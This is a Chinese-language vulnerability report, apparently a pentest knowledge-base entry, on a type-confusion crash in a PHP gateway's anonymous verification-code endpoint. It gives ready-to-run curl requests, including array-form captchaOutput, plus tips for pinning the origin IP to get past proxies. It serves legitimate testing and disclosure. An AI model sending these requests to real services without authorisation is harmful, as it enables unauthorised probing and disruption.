# /users/getVerificationCode 数组型 captchaOutput → PHP 未捕获致命错误（HTTP 500 / 0 字节）

## 1. 指纹与前置
- 目标为 `POST /api/v1/index.php` + `module=` form 参数路由的 PHP 多租户网关；**正常业务响应恒为 `HTTP 200` + `{"status":"SUCCESS|ERROR","data":...,"timestamp":"...","runTime":N}`**。
- 本缺陷**零凭据**：不需要账号、Cookie、accessId/accessToken、验证码，只需要该租户的 `merchantId`（SPA 首页内联 `var CONFIG` 或 `module=/merchants/getPublicInfo` 可取得）。
- 必须直连源站：`curl --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP>`；平台/本机 mitm 代理会 TLS EOF 或改写响应体，是最主要的假阴性来源。
- 串行 ≥2s，只做点值复现，不批量（本 module 属发码链路，前一步即崩，但仍应按低强度处理）。

## 2. 复现（五发矩阵，唯一变量是 captchaOutput 的形态）
```bash
H='<API_HOST>'; IP='<ORIGIN_IP>'; MID='<merchantId>'; MOB='<手机号>'
R="--resolve $H:443:$IP"
U="https://$H/api/v1/index.php"

# ① 缺省 captchaOutput
curl -sk --noproxy '*' $R -m 20 -D - -o body1.json -X POST "$U" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/getVerificationCode&merchantId=$MID&channel=SMS&mobile=$MOB" \
  -w 'http=%{http_code} bytes=%{size_download}\n'

# ② 空串  ③ 伪造串  ④ 数字型（期望全部与 ① 逐字节同形）
curl -sk --noproxy '*' $R -m 20 -X POST "$U" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/getVerificationCode&merchantId=$MID&channel=SMS&mobile=$MOB&captchaOutput=" 
curl -sk --noproxy '*' $R -m 20 -X POST "$U" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/getVerificationCode&merchantId=$MID&channel=SMS&mobile=$MOB&captchaOutput=test0001"
curl -sk --noproxy '*' $R -m 20 -X POST "$U" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/getVerificationCode&merchantId=$MID&channel=SMS&mobile=$MOB&captchaOutput=1"

# ⑤ 数组型（主判据）
curl -sk --noproxy '*' $R -m 20 -D hdr5.txt -o body5.bin -X POST "$U" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/users/getVerificationCode&merchantId=$MID&channel=SMS&mobile=$MOB&captchaOutput[]=1" \
  -w 'http=%{http_code} bytes=%{size_download}\n'
wc -c body5.bin      # 期望 0
```

## 3. 判据（缺一不可）
- ①~④ 标量形态：`HTTP 200` / 约 **109 字节** / `{"status":"ERROR","data":{"message":"Invalid Captcha!"},"timestamp":"...","runTime":N}` → 路由、租户、captcha 校验分支均正常。
- ⑤ 数组形态：`HTTP 500` + `size_download=0` + 响应体完全为空，**无 Content-Type JSON、无 status/data/timestamp/runTime** → PHP-FPM 层未捕获致命错误（`display_errors` 关闭时的典型 0B 500）。
- **决定性分叉**：同一入口、同一批、仅把标量换成 `captchaOutput[]`，即从 200/109B 翻到 500/0B —— 就是「数组未经类型校验被当 string 传给阿里云 captcha SDK」的直接证据。
- **必须排除整站故障**：同批标量请求仍 200 即证明网关与租户正常。
- **跨租户旁证**：另一同后端品牌域上对同一 module 亦记录到 500/0B ⇒ 与租户无关，是 handler 代码路径缺陷。

## 4. 影响与边界
- 仅观测到「恒崩 + 空响应」：**未取得堆栈回显、未取得状态写入、未取得鉴权绕过**，属参数类型校验缺失 + 可用性问题，定级 low。
- 若目标开启 `display_errors`，或后续在该路径引入参数解析链/对象反序列化，同一入口可升级为堆栈泄露或未初始化对象消费的入口 —— 复测时应优先确认响应体长度是否从 0 变成非 0。
- 与同网关 `/games/updateAccount` 恒 500+0B（kb#28210）属同一响应签名家族，但那条需要有效 accessToken、触发点是必填/类型缺失；本条是**匿名 + 类型混淆**，两者的判据可互相引用。

## 5. 常见假阴性 / 坑
1. 走代理：得到 502/000 或被改写的 200 → 必须 `--noproxy '*'`（必要时 `--resolve` 钉源站 IP）。
2. 用了站点主域而不是该 `merchantId` 对应的 API Host → 404 / SPA 兜底，误判「接口不存在」。
3. 把 `200 + status=ERROR` 当成「没崩」：本缺陷唯一判据是 **500 + 0B**。
4. 只改值不改形态（`captchaOutput=1` 与 `captchaOutput[]=1` 是两回事）→ 拿不到 500。
5. 用 JSON body 提交 → PHP 不会把它解析成数组，不会触发。
6. 只发一次就下结论：至少要有 1 发标量对照 + 1 发数组命中同批对照。